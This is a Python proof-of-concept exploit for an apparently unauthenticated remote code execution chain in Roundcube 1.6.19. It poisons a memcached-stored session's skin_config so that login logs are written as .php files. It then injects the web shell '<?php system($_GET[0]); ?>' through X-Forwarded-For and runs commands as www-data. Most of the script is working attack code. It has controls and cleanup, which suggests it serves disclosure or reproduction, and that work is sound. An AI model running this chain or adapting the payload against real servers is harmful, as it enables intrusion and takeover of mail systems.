#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Requirements: python3 (3.8+).  Standard library only -- no third-party packages.
"""
Roundcube 1.6.19: unauthenticated remote code execution via skin-config log injection.

    $_SESSION['skin_config']  is promoted to *global configuration* by the JSON
    output class  (program/include/rcmail_output_json.php:46-53)  ->
    `log_file_ext` becomes ".php" and `log_logins` becomes true  ->
    the pre-authentication failed-login logging path writes
    <log_dir>/userlogins.php  with an unescaped X-Forwarded-For value in it
    (rcube_utils::remote_ip(), program/lib/Roundcube/rcube_utils.php:1041-1060) ->
    the file is requested over HTTP and Apache executes the PHP inside it.

The attacker needs no account, no login, and does not choose the target
directory: `log_dir` is the deployment's own value, i.e. the `logs/` directory
that Roundcube's own INSTALL file requires the webserver to have write access to.

Precondition (the only one, same as the "writable session backend" premise):
`session_storage` is one of memcache / memcached / redis and that backend is
reachable by the attacker.  The shipped default is `db`, in which case this
chain does not apply.

------------------------------------------------------------------------------
TARGET / HOW TO RUN
------------------------------------------------------------------------------
The reference target is a stock Roundcube 1.6.19 served by Apache 2.4 with
mod_php, whose virtual hosts are NOT published to the host - the script
therefore drives it through `docker exec` (curl inside the container), which
also gives raw TCP access to the session backend.  Everything else - session
bootstrap, PHP serialization, payload construction, the assertions - is done
here, in Python.

    python3 poc.py                      # identity gate + main leg + controls
    python3 poc.py --legs main
    python3 poc.py --no-identity        # skip the release-identity gate
    python3 poc.py --help

Reference environment (`rcapache-legacy`), reproduced by the script below:

    /srv/rc        official roundcubemail-1.6.19-complete.tar.gz (unmodified)
                   session_storage = memcached   [the premise the attacker supplies]
                   log_dir         = /srv/rc/logs/    (deployment's own value)
                   log_file_ext / log_logins are NOT set  (stock defaults)
    :8090          AllowOverride None  -> Apache 2.4 DEFAULT: the shipped
                   logs/.htaccess is ignored, /logs/ is reachable
    :8091          AllowOverride All   -> the shipped logs/.htaccess applies (control)
    /srv/rcstock   same release with the SHIPPED DEFAULT `db` session storage (control)
                   served on :8093
    memcached      bound to 127.0.0.1:11211 inside the container

Exit code 0 = the chain reproduced (RCE proven); 1 = not reproduced;
3 = the source-identity gate refused to run.
"""

import argparse
import hashlib
import os
import re
import subprocess
import sys
import time
import urllib.parse

# --------------------------------------------------------------------------- #
# configuration
# --------------------------------------------------------------------------- #

DEFAULT_CONTAINER = "rcapache-legacy"
DEFAULT_PRISTINE = "./src/pristine-1.6.19/roundcubemail-1.6.19"
DEFAULT_DOCROOT = "/srv/rc"           # stock 1.6.19, session_storage = memcached
DEFAULT_STOCK_DB = "/srv/rcstock"     # same release, shipped default `db` storage

PORT_MAIN = 8090     # AllowOverride None (Apache 2.4 default)
PORT_HTACCESS = 8091  # AllowOverride All   (negative control)
PORT_DBSTORAGE = 8093  # /srv/rcstock - shipped default `db` session storage

MEMCACHE = "127.0.0.1:11211"

# files whose content decides whether the trees under test are the official release
IDENTITY_FILES = [
    ("program/include/rcmail_output_json.php", "002f39a52b835ccc4483fdc3ed8d4651"),
    ("program/include/rcmail.php",             "ad686270ad6d2b802dd60724e40ae473"),
    ("program/lib/Roundcube/rcube.php",        "dbc874221e9f5d01764d83a7e4bb9c93"),
    ("program/lib/Roundcube/rcube_utils.php",  "4ecb96f05560786857304d4d2b6ca03c"),
    ("program/lib/Roundcube/session/memcached.php", "c96366442adbedd4e5e1817bb28bbbb3"),
    ("program/lib/Roundcube/bootstrap.php",    "aa5ed49a98d6db91844d5d79bf23d447"),
    ("public_html/index.php",                  "0e98f8f2a041da0b399fa8af0a4dbb95"),
]

# what the attacker appends to the (already present) `skin_config` entry.
# NOTE: no `log_dir` - the drop location stays the deployment's own value.
SKIN_CONFIG_KEYS = {"log_file_ext": ".php", "log_logins": True}

PHP_PAYLOAD = "<?php system($_GET[0]); ?>"   # ends up in the X-Forwarded-For log field

OK = True


# --------------------------------------------------------------------------- #
# small helpers
# --------------------------------------------------------------------------- #

def sh(cmd, input_bytes=None, timeout=60):
    """Run a command on this host, return (returncode, stdout_bytes, stderr_bytes)."""
    try:
        p = subprocess.run(cmd, input=input_bytes, stdout=subprocess.PIPE,
                           stderr=subprocess.PIPE, timeout=timeout)
        return p.returncode, p.stdout, p.stderr
    except subprocess.TimeoutExpired as e:
        return 28, e.stdout or b"", (e.stderr or b"") + b"<timeout>"


def dexec(container, *args, **kw):
    """docker exec -i <container> <args...>"""
    return sh(["docker", "exec", "-i", container, *args], **kw)


def dcurl(container, url, headers=None, post=None, timeout=30):
    """One HTTP request made from inside the container, returning (status, headers, body)."""
    cmd = ["curl", "-s", "-i", "--max-time", "20"]
    for h in (headers or []):
        cmd += ["-H", h]
    if post is not None:
        cmd += ["--data", post]
    cmd.append(url)
    raw = dexec(container, *cmd, timeout=timeout)[1].decode("utf-8", "replace")
    head, _, body = raw.partition("\r\n\r\n")
    lines = head.split("\r\n")
    status = 0
    m = re.match(r"HTTP/\d\.\d\s+(\d+)", lines[0] if lines else "")
    if m:
        status = int(m.group(1))
    return status, head, body


def memcached(container, command_bytes, timeout=15):
    """Speak the memcached text protocol through curl's telnet:// transport.

    The container has no python/nc/socat, but it does have curl, and curl can
    write stdin to a socket.  All protocol bytes are built here.
    """
    rc, out, _ = dexec(container, "curl", "-s", "--max-time", "8",
                       "telnet://" + MEMCACHE, input_bytes=command_bytes, timeout=timeout)
    return out


def mc_get(container, key):
    reply = memcached(container, b"get " + key.encode() + b"\r\n")
    m = re.match(br"VALUE\s+(\S+)\s+(\d+)\s+(\d+)\r\n", reply)
    if not m:
        return None, None
    flags, length = int(m.group(2)), int(m.group(3))
    start = m.end()
    return flags, reply[start:start + length]


def mc_set(container, key, flags, data, exptime=3600):
    cmd = b"set %s %d %d %d\r\n%s\r\n" % (key.encode(), flags, exptime, len(data), data)
    return memcached(container, cmd).decode("latin-1").strip()


def md5_local(path):
    h = hashlib.md5()
    with open(path, "rb") as fh:
        for chunk in iter(lambda: fh.read(1 << 16), b""):
            h.update(chunk)
    return h.hexdigest()


# --------------------------------------------------------------------------- #
# PHP (de)serialization - the session backend value is a php-serialized array
# --------------------------------------------------------------------------- #

def php_unserialize(buf, i=0):
    t = buf[i:i + 1]
    if t == b"a":
        j = buf.index(b":", i + 2)
        n = int(buf[i + 2:j])
        i = j + 1
        assert buf[i:i + 1] == b"{"
        i += 1
        out = {}
        for _ in range(n):
            k, i = php_unserialize(buf, i)
            v, i = php_unserialize(buf, i)
            out[k] = v
        assert buf[i:i + 1] == b"}"
        return out, i + 1
    if t == b"s":
        j = buf.index(b":", i + 2)
        n = int(buf[i + 2:j])
        i = j + 1
        assert buf[i:i + 1] == b'"'
        i += 1
        val = buf[i:i + n]
        assert buf[i + n:i + n + 1] == b'"'
        assert buf[i + n + 1:i + n + 2] == b";"
        return val, i + n + 2
    if t == b"i":
        j = buf.index(b";", i)
        return int(buf[i + 2:j]), j + 1
    if t == b"b":
        return buf[i + 2:i + 3] == b"1", i + 4
    if t == b"d":
        j = buf.index(b";", i)
        return float(buf[i + 2:j]), j + 1
    if t == b"N":
        return None, i + 2
    raise ValueError("unexpected php-serialize type %r" % t)


def php_serialize(o):
    if isinstance(o, dict):
        out = b"a:%d:{" % len(o)
        for k, v in o.items():
            out += php_serialize(k) + php_serialize(v)
        return out + b"}"
    if isinstance(o, bytes):
        return b's:%d:"%s";' % (len(o), o)
    if isinstance(o, str):
        return php_serialize(o.encode())
    if isinstance(o, bool):
        return b"b:%d;" % (1 if o else 0)
    if isinstance(o, int):
        return b"i:%d;" % o
    if isinstance(o, float):
        return b"d:%s;" % repr(o).encode()
    if o is None:
        return b"N;"
    raise TypeError(type(o))


# --------------------------------------------------------------------------- #
# steps
# --------------------------------------------------------------------------- #

def identity(container, docroot, pristine):
    ok = True
    print("[*] identity: %s in %s vs %s" % (docroot, container, pristine))
    for rel, expected in IDENTITY_FILES:
        in_c = dexec(container, "md5sum", "%s/%s" % (docroot, rel))[1].decode().split()
        got_c = in_c[0] if in_c else "?"
        local = os.path.join(pristine, rel)
        got_p = md5_local(local) if os.path.exists(local) else "?"
        good = (got_c == got_p == expected)
        ok = ok and good
        print("    %-4s %s" % ("OK" if good else "FAIL", rel))
        if not good:
            print("         container=%s  reference=%s  expected=%s" % (got_c, got_p, expected))
    return ok


def preconditions(container, docroot, port):
    """Read back the deployment's own effective settings - all of them."""
    ver = dexec(container, "grep", "-o",
                r"RCUBE_VERSION', '[^']*", "%s/program/lib/Roundcube/bootstrap.php" % docroot)
    ver = ver[1].decode().strip().replace("RCUBE_VERSION', '", "")
    cfg = dexec(container, "php", "-r",
                '$config=[]; include "%s/config/config.inc.php"; '
                'foreach (["session_storage","memcache_hosts","log_dir","log_file_ext","log_logins","temp_dir"] as $k) '
                'printf("%%s = %%s\\n", $k, var_export($config[$k] ?? null, true));' % docroot)[1].decode()
    print("[0] preconditions (read from the deployment itself, not from this script)")
    print("    version (bootstrap.php)  = %s" % ver)
    for line in cfg.strip().splitlines():
        print("    %s" % line)
    print("    -> log_file_ext / log_logins unset = the stock defaults, i.e. '.log' and false")


def bootstrap(container, port):
    """A brand-new anonymous session: one GET, no credentials."""
    status, head, body = dcurl(container, "http://127.0.0.1:%d/" % port)
    cname = sid = token = None
    m = re.search(r"Set-Cookie:\s*([A-Za-z0-9_]+)=([a-z0-9]+);", head, re.I)
    if m:
        cname, sid = m.group(1), m.group(2)
    m = re.search(r'name="_token"[^>]*value="([^"]+)"', body)
    if m:
        token = m.group(1)
    print("[1] bootstrap an anonymous session")
    print("    GET / -> HTTP %d  cookie=%s session=%s" % (status, cname, sid))
    print("    request_token taken from the login form = %s" % token)
    return cname, sid, token


def read_session(container, sid, quiet=False):
    flags, raw = mc_get(container, sid)
    if raw is None:
        return None, None, None
    if not quiet:
        print("[2] read the session from the backend the deployment itself configured (memcached)")
        print("    VALUE %s %s %d" % (sid, flags, len(raw)))
        print("    %s" % raw.decode("latin-1"))
    arr, consumed = php_unserialize(raw)
    assert consumed == len(raw), "php-unserialize did not consume the whole value"
    assert php_serialize(arr) == raw, "php-serialize round-trip is not byte-identical"
    if not quiet:
        print("    round-trip php_serialize(php_unserialize(x)) == x : True")
        print("    NOTE: skin_config is ALREADY in the session - the application puts it there itself")
    assert b"skin_config" in arr[b"vars"], "the app's own skin_config is missing"
    return arr, raw, flags


def poison(container, sid, arr, flags, write=True, quiet=False):
    poison_ser = php_serialize(SKIN_CONFIG_KEYS)          # a:2:{s:12:"log_file_ext";s:4:".php";s:10:"log_logins";b:1;}
    new_vars = arr[b"vars"] + b"skin_config|" + poison_ser
    if not quiet:
        print("[3] ATTACK: append to skin_config (two keys - the attacker picks no directory)")
        print("    skin_config|%s" % poison_ser.decode())
    if not write:
        if not quiet:
            print("    (CONTROL: nothing written to the session backend)")
        return None
    new_arr = {b"changed": int(time.time()), b"ip": arr.get(b"ip", b"127.0.0.1"), b"vars": new_vars}
    data = php_serialize(new_arr)
    if not quiet:
        print("    stored value  %s" % data.decode("latin-1"))
    result = mc_set(container, sid, 4, data)             # flags=4 == "php-serialized, uncompressed"
    if not quiet:
        print("    set %s 4 3600 %d -> %s" % (sid, len(data), result))
    return result


def trigger(container, port, cname, sid, token, remote=True, quiet=False):
    """One unauthenticated failed login carrying the payload in a request header."""
    post = urllib.parse.urlencode({"_task": "login", "_action": "login",
                                   "_token": token or "", "_user": "alice", "_pass": "x"})
    if remote:                                            # 1.6.x: `_remote` selects the JSON output
        post += "&_remote=1"
    headers = ["Cookie: %s=%s" % (cname, sid),
               "X-Forwarded-For: %s" % PHP_PAYLOAD]
    status, _, _ = dcurl(container, "http://127.0.0.1:%d/" % port, headers=headers, post=post)
    if not quiet:
        print("[4] one unauthenticated failed login, payload in X-Forwarded-For"
              " (remote_ip() does not filter it)")
        print("    POST / (_task=login&_action=login&_user=alice%s) -> HTTP %d"
              % ("&_remote=1" if remote else "", status))
    return status


def check_file(container, docroot, quiet=False):
    rc, out, _ = dexec(container, "ls", "-l", "%s/logs/userlogins.php" % docroot)
    found = rc == 0
    if not quiet:
        print("[5] the deployment's own log directory (%s/logs/)" % docroot)
        print("    %s" % (out.decode().strip() if found else "userlogins.php : MISSING"))
    return found


def execute(container, port, docroot, cmd, quiet=False):
    url = "http://127.0.0.1:%d/logs/userlogins.php?0=%s" % (port, urllib.parse.quote(cmd))
    status, _, body = dcurl(container, url)
    if not quiet:
        print("    GET /logs/userlogins.php?0=%s -> HTTP %d" % (cmd, status))
        for line in body.strip().splitlines()[:6]:
            print("      %s" % line[:200])
    return status, body


def cleanup(container, docroot):
    dexec(container, "sh", "-c",
          "rm -f %s/logs/userlogins.php %s/logs/errors.php" % (docroot, docroot))


# --------------------------------------------------------------------------- #
# legs
# --------------------------------------------------------------------------- #

def leg_main(a):
    global OK
    cname, sid, token = bootstrap(a.container, PORT_MAIN)
    if not (sid and token):
        print("[!] bootstrap failed"); OK = False; return
    arr, raw, flags = read_session(a.container, sid)
    if arr is None:
        print("[!] the session backend returned nothing for %s - is session_storage=memcached?" % sid)
        OK = False; return
    poison(a.container, sid, arr, flags)
    trigger(a.container, PORT_MAIN, cname, sid, token)
    written = check_file(a.container, a.docroot)
    print("[6] execute it over HTTP - the file is parsed by the webserver as PHP")
    status, body = execute(a.container, PORT_MAIN, a.docroot, "id")
    rce = "uid=33(www-data)" in body
    print("    --> arbitrary command execution as the webserver user : %s" % rce)
    if rce:
        print("[6b] a second, unrelated command")
        execute(a.container, PORT_MAIN, a.docroot, "uname -a")
    OK = OK and written and rce
    cleanup(a.container, a.docroot)
    return sid


def leg_controls(a, sid_used):
    global OK
    print("\n[7] CONTROLS")

    # C1 - the same request without the session write
    cleanup(a.container, a.docroot)
    cname, sid, token = bootstrap(a.container, PORT_MAIN)
    arr, raw, flags = read_session(a.container, sid, quiet=True)
    poison(a.container, sid, arr, flags, write=False, quiet=True)
    trigger(a.container, PORT_MAIN, cname, sid, token, quiet=True)
    c1_file = check_file(a.container, a.docroot, quiet=True)
    c1_status, _ = execute(a.container, PORT_MAIN, a.docroot, "id", quiet=True)
    print("    C1 no session write -> file written=%s  HTTP %d" % (c1_file, c1_status))
    OK = OK and (not c1_file)

    # C2 - the shipped logs/.htaccess is honoured (AllowOverride All)
    cleanup(a.container, a.docroot)
    cname, sid, token = bootstrap(a.container, PORT_HTACCESS)
    arr, raw, flags = read_session(a.container, sid, quiet=True)
    poison(a.container, sid, arr, flags, quiet=True)
    trigger(a.container, PORT_HTACCESS, cname, sid, token, quiet=True)
    c2_file = check_file(a.container, a.docroot, quiet=True)
    c2_status, _ = execute(a.container, PORT_HTACCESS, a.docroot, "id", quiet=True)
    print("    C2 AllowOverride All -> file written=%s  HTTP %d (denied by the shipped .htaccess)"
          % (c2_file, c2_status))
    OK = OK and c2_file and c2_status == 403

    # C3 - a deployment with the SHIPPED DEFAULT session storage ('db')
    cleanup(a.container, DEFAULT_STOCK_DB)
    cname, sid, token = bootstrap(a.container, PORT_DBSTORAGE)
    arr, raw, flags = read_session(a.container, sid, quiet=True)
    if arr is not None:
        poison(a.container, sid, arr, flags, quiet=True)
    trigger(a.container, PORT_DBSTORAGE, cname, sid, token, quiet=True)
    c3_file = check_file(a.container, DEFAULT_STOCK_DB, quiet=True)
    c3_status, _ = execute(a.container, PORT_DBSTORAGE, DEFAULT_STOCK_DB, "id", quiet=True)
    print("    C3 shipped default `db` session storage -> file written=%s  HTTP %d"
          % (c3_file, c3_status))
    OK = OK and (not c3_file) and c3_status == 404
    cleanup(a.container, DEFAULT_STOCK_DB)


# --------------------------------------------------------------------------- #
# main
# --------------------------------------------------------------------------- #

def main():
    ap = argparse.ArgumentParser(
        description="Roundcube: unauthenticated RCE via skin-config log injection",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__.split("TARGET / HOW TO RUN")[-1])
    ap.add_argument("--container", default=DEFAULT_CONTAINER)
    ap.add_argument("--docroot", default=DEFAULT_DOCROOT)
    ap.add_argument("--pristine", default=DEFAULT_PRISTINE)
    ap.add_argument("--legs", default="main,controls")
    ap.add_argument("--no-identity", action="store_true")
    ap.add_argument("--no-cleanup", action="store_true")
    a = ap.parse_args()

    legs = {x.strip() for x in a.legs.split(",") if x.strip()}

    print("=" * 79)
    print(" Roundcube 1.6.19 - unauthenticated RCE via skin-config log injection")
    print("=" * 79)
    print("[*] container = %s   docroot = %s" % (a.container, a.docroot))
    print("[*] vhosts    = :%d AllowOverride None (default)  :%d AllowOverride All  :%d default `db` storage"
          % (PORT_MAIN, PORT_HTACCESS, PORT_DBSTORAGE))

    if not a.no_identity:
        if not identity(a.container, a.docroot, a.pristine):
            print("\n[!] source identity does NOT match the reference tree.")
            print("    Refusing to make any claim about this target (--no-identity to override).")
            return 3
        print("[*] source identity asserted (content hash == official 1.6.19 release)\n")

    preconditions(a.container, a.docroot, PORT_MAIN)

    cleanup(a.container, a.docroot)
    before = check_file(a.container, a.docroot)
    if before:
        print("[!] userlogins.php already exists before the attack - refusing (stale state)")
        return 3
    print("    (fresh: logs/userlogins.php does not exist before the attack)\n")

    sid_used = None
    if "main" in legs:
        sid_used = leg_main(a)
    if "controls" in legs:
        leg_controls(a, sid_used)

    if not a.no_cleanup:
        cleanup(a.container, a.docroot)
        cleanup(a.container, DEFAULT_STOCK_DB)
        print("\n[8] cleanup: the generated .php log files were removed")

    print("\n" + "=" * 79)
    print("RESULT:", "VULNERABLE -- unauthenticated arbitrary code execution as www-data"
          if OK else "NOT REPRODUCED")
    return 0 if OK else 1


if __name__ == "__main__":
    sys.exit(main())
